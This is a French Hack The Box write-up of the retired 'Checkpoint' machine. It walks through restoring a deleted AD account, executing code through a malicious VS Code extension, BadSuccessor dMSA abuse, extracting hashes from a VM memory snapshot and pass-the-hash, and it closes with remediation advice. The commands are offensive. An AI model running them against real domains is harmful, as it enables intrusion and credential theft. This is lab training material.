---
id: "HTB-2026-CHECKPOINT"
title: "HTB Checkpoint : writeup BadSuccessor dMSA (Moyen Windows)"
seoTitle: "HTB Checkpoint : writeup BadSuccessor dMSA"
seoDescription: "Writeup HTB Checkpoint (checkpoint.htb), Windows moyen : compte restauré, extension VS Code piégée, BadSuccessor, puis snapshot de VM jusqu'à Domain Admin."
excerpt: "Writeup HTB Checkpoint (checkpoint.htb), Windows moyen : compte restauré, extension VS Code piégée, BadSuccessor, puis snapshot de VM jusqu'à Domain Admin."
date: "2026-06-13"
updated: "2026-12-08"
retired: "2026-10-24"
tags: ["WRITEUP", "HACKTHEBOX", "WINDOWS", "MEDIUM", "ACTIVE-DIRECTORY", "BADSUCCESSOR", "DMSA", "VOLATILITY", "PASS-THE-HASH"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "WINDOWS"
difficulty: "MEDIUM"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Le chemin suivi

Checkpoint est une machine Active Directory en « assumed breach » sous Windows Server 2025. La chaîne consignée dans les notes est la suivante : **`alex.turner` → restauration de l'objet supprimé `mark.davies` → réutilisation de mot de passe pour obtenir l'écriture sur le partage d'extensions `DevDrop` → exécution de code en tant que `ryan.brooks` via une extension VS Code piégée → BadSuccessor sur un dMSA pour récupérer `svc_deploy` → lecture de `VMBackups` → extraction du hash de l'Administrateur local depuis un snapshot mémoire VMware → pass-the-hash en Administrateur**. Chaque maillon est une faute de contrôle d'accès ou de confiance, jamais une corruption mémoire : c'est ce qui en fait un bon tour d'horizon de l'escalade AD moderne.

`checkpoint.htb` est le domaine et `DC01.checkpoint.htb` l'unique hôte. `<LAB_IP>` est l'adresse attribuée à chaque session VPN. Les mots de passe, hashes NTLM et flags récupérés dans le lab sont remplacés par des marqueurs comme `<PASSWORD>` et `<ADMIN_HASH>`.

## Confirmer la surface

Un scan de services par défaut renvoie l'empreinte classique d'un contrôleur de domaine : DNS (53), Kerberos (88), LDAP et LDAPS (389/636), SMB (445), catalogue global (3268/3269), ADWS (9389) et WinRM (5985).

```bash
nmap -Pn -sC -sV -oA nmap_initial <LAB_IP>
```

L'hôte s'annonce comme `DC01` dans le domaine `checkpoint.htb`, la signature SMB est requise, et l'horloge du DC avance de plusieurs heures sur la machine d'attaque. Ce décalage compte : Kerberos rejette les tickets dont l'horodatage dérive trop, donc tout outillage à base de tickets exige ensuite une horloge alignée (`ntpdate`/`faketime`). On enregistre le nom avant de tester quoi que ce soit qui dépende des noms d'hôtes :

```bash
printf '<LAB_IP> dc01.checkpoint.htb checkpoint.htb\n' >> /etc/hosts
```

Checkpoint est un scénario **assumed breach** : un compte peu privilégié est fourni, `alex.turner` avec un mot de passe connu. Les binds anonymes et invités SMB/LDAP ne révèlent rien d'utile, ce qui est attendu sur un DC durci ; les identifiants fournis sont le vrai point de départ.

## Énumérer en tant que `alex.turner` et trouver l'objet supprimé

On valide les identifiants et on liste les partages :

```bash
netexec smb <LAB_IP> -u 'alex.turner' -p '<PASSWORD>' --shares
```

`DevDrop` attire l'œil : sa description indique qu'il contient des extensions VS Code `.vsix` approuvées (moteur `1.118.0`), et Alex n'a que la **lecture**. `VMBackups` est visible mais refusé. L'étape logique suivante est de cartographier qui peut écrire quoi : on collecte les données BloodHound et on interroge directement les objets modifiables.

```bash
bloodyAD -d checkpoint.htb --host dc01.checkpoint.htb -u alex.turner -p '<PASSWORD>' get writable
```

Le résultat décisif : `alex.turner` possède le droit d'**écriture** sur un objet *supprimé* — `CN=Mark Davies\0ADEL:...,CN=Deleted Objects,DC=checkpoint,DC=htb` — ainsi que sur son conteneur.

### Pourquoi un objet supprimé reste dangereux

Lorsqu'Active Directory supprime un objet, il ne l'efface pas immédiatement : il le place en « tombstone » (et, avec la corbeille AD, conserve la plupart des attributs) afin de pouvoir le restaurer pendant une fenêtre de rétention. Durant cette fenêtre, l'objet garde une ACL. Si vous pouvez l'écrire, vous pouvez effacer l'attribut `isDeleted` et le restaurer. Checkpoint donne précisément ce droit à Alex : un compte « supprimé » est en réalité un compte dormant contrôlable par l'attaquant.

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u alex.turner -p '<PASSWORD>' \
  set restore 'CN=Mark Davies\0ADEL:...,CN=Deleted Objects,DC=checkpoint,DC=htb'
```

Mark Davies redevient un utilisateur actif. En testant l'évidence — la réutilisation de mot de passe — on constate que Mark s'authentifie avec le même mot de passe qu'Alex, et relister les partages révèle le gain :

```bash
netexec smb <LAB_IP> -u 'mark.davies' -p '<PASSWORD>' --shares   # DevDrop -> READ,WRITE
```

Mark peut désormais déposer des fichiers dans le dépôt d'extensions.

## Exécution de code via une extension VS Code piégée

### Pourquoi écrire dans `DevDrop` revient à exécuter du code

`DevDrop` alimente un processus automatisé qui installe les paquets `.vsix` approuvés dans le VS Code d'un développeur. Un `.vsix` n'est qu'une archive ZIP avec un manifeste déclarant un *événement d'activation* et un point d'entrée JavaScript. Quand VS Code charge une extension, il exécute ce JavaScript dans le contexte de l'utilisateur dont l'éditeur tourne — ici `ryan.brooks`. Installer automatiquement des paquets depuis un partage inscriptible est donc une primitive d'exécution de type « supply chain » : qui contrôle le partage contrôle le code exécuté dans la session de Ryan.

Un manifeste minimal correspondant au moteur annoncé s'active immédiatement :

```json
{
  "name": "demo", "publisher": "checkpoint", "version": "1.0.0",
  "engines": { "vscode": "^1.118.0" },
  "activationEvents": ["*"],
  "main": "./extension.js"
}
```

La fonction `activate` d'`extension.js` est le code qui s'exécute en tant que Ryan. Pour un accès interactif, elle lance un reverse shell avec le `child_process` de Node ; les notes utilisent aussi une variante volontairement étroite qui se contente de lire le flag de Ryan et de l'envoyer à un listener. On empaquette et on téléverse :

```bash
npx --yes @vscode/vsce package --no-dependencies -o userflag.vsix
smbclient '//<LAB_IP>/DevDrop' -U 'checkpoint.htb/mark.davies%<PASSWORD>' -c 'put userflag.vsix'
```

Après environ une minute, le workflow installe l'extension et la charge utile s'exécute en tant que `checkpoint\ryan.brooks`.

### Pourquoi le flag utilisateur doit être lu en tant que Ryan

Un détail à retenir : sur Checkpoint, l'ACL du flag utilisateur refuse même l'Administrateur et `NT AUTHORITY\SYSTEM`. Les notes confirment qu'un shell Administrateur ultérieur, et même un contexte SYSTEM via `smbexec`, se heurtent tous deux à un *Access denied* sur `C:\Users\ryan.brooks\Desktop\user.txt`. Le flag n'est lisible que dans la session de Ryan — ce qui explique précisément l'intérêt du passage par l'extension et pourquoi on ne peut pas le court-circuiter avec le hash de l'Administrateur obtenu plus tard.

## BadSuccessor : de `ryan.brooks` à `svc_deploy`

Depuis le contexte de Ryan, BloodHound montre qu'il peut créer des objets dans `OU=DMSAHolder,DC=checkpoint,DC=htb`.

### Pourquoi cela suffit

Windows Server 2025 a introduit les comptes de service gérés délégués (dMSA) et une fonctionnalité de migration permettant à un dMSA de « succéder » à un compte hérité. BadSuccessor en abuse : un principal pouvant créer un dMSA dans une OU peut positionner les attributs de succession/migration pour que le KDC traite le nouveau dMSA comme l'héritier d'un compte cible, puis lui remette le matériel de clé de ce compte. Créer un seul objet devient une primitive de vol de clés.

Le ticket Kerberos de Ryan étant exporté (Rubeus) puis converti en ccache, on crée le dMSA ciblant `svc_deploy` :

```bash
bloodyAD --host dc01.checkpoint.htb -d checkpoint.htb -u ryan.brooks -k ccache=ryan.ccache \
  add badSuccessor evil-dmsa \
  -t 'CN=SVC_DEPLOY,OU=SERVICEACCOUNTS,DC=CHECKPOINT,DC=HTB' \
  --ou 'OU=DMSAHolder,DC=checkpoint,DC=htb'
```

Le KDC renvoie l'ancienne clé de `svc_deploy` (son NTLM/RC4). On la valide par pass-the-hash :

```bash
netexec smb <LAB_IP> -u svc_deploy -H <SVC_DEPLOY_HASH>
```

## VMBackups et forensique mémoire

`svc_deploy` peut enfin lire `VMBackups`, qui contient un répertoire de sauvegarde nocturne avec un snapshot VMware. On ne télécharge que l'image mémoire — le fichier `.vmem` contient la RAM vivante :

```bash
smbclient '//<LAB_IP>/VMBackups' -U 'checkpoint.htb/svc_deploy%<SVC_DEPLOY_HASH>' --pw-nt-hash \
  -c 'cd "NightlyBackup_2024-11-01/memory forensics"; get "Windows Server 2019-Snapshot1.vmem"'
```

### Pourquoi une image mémoire livre des hashes

Un système Windows en fonctionnement garde en mémoire les ruches de registre `SAM`, `SYSTEM` et `SECURITY`. LSASS et le cache du registre contiennent les hashes des comptes locaux tant que la machine est active : un instantané de RAM est donc un dump d'identifiants figé dans le temps. Volatility lit les ruches directement dans l'image et reconstruit les hashes :

```bash
vol -q -f 'Windows Server 2019-Snapshot1.vmem' windows.info.Info
vol -q -f 'Windows Server 2019-Snapshot1.vmem' windows.registry.hivelist.HiveList
vol -q -f 'Windows Server 2019-Snapshot1.vmem' windows.hashdump.Hashdump
```

Le dump fournit le hash NT de l'`Administrator` local (`<ADMIN_HASH>`).

## Domain Administrator et flag root

### Pourquoi le hash suffit

L'authentification NTLM prouve la connaissance du hash, pas du mot de passe en clair : un hash NT récupéré peut donc être rejoué directement (« pass-the-hash »). Le hash Administrateur du snapshot est accepté par le DC en direct :

```bash
netexec smb <LAB_IP> -u administrator -H <ADMIN_HASH>
```

De là, le flag root se lit via exécution distante en tant qu'Administrateur (contrairement au flag utilisateur, `root.txt` est lisible dans ce contexte) :

```bash
netexec smb <LAB_IP> -u administrator -H <ADMIN_HASH> \
  -x 'powershell -NoProfile -Command "Get-Content C:\Users\max.palmer\Desktop\root.txt"'
```

## Remédiation et vérifications

- Verrouiller le conteneur Deleted Objects et les objets tombstone : seuls des principaux de haute confiance devraient y détenir l'écriture. Restaurer un compte ne doit pas être une primitive de déplacement latéral.
- Supprimer la réutilisation de mots de passe entre comptes ; la restauration n'a eu de valeur que parce que Mark partageait le mot de passe d'Alex.
- Ne jamais installer automatiquement des paquets depuis un partage inscriptible par l'utilisateur. Signer et vérifier les extensions, et exécuter l'installeur au moindre privilège pour qu'un `.vsix` malveillant ne puisse pas s'exécuter en tant que développeur.
- Considérer le droit de créer un dMSA dans une OU comme un chemin vers les comptes qu'il peut succéder ; auditer les ACL d'OU sous Server 2025 pour BadSuccessor et appliquer les recommandations de l'éditeur.
- Protéger les snapshots mémoire de VM comme des coffres à identifiants — restreindre le partage de sauvegarde et chiffrer les snapshots au repos, car un `.vmem` est un dump de hashes vivant.

## Références

- Notes de lab : `rstride/htb` `box/windows/medium/checkpoint/writeup.md`
- [0xdf — HTB: Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html) (date de retrait : 24 oct. 2026)
- [Akamai — BadSuccessor : abus de dMSA pour l'escalade dans Active Directory](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [Documentation Volatility 3](https://volatility3.readthedocs.io/)
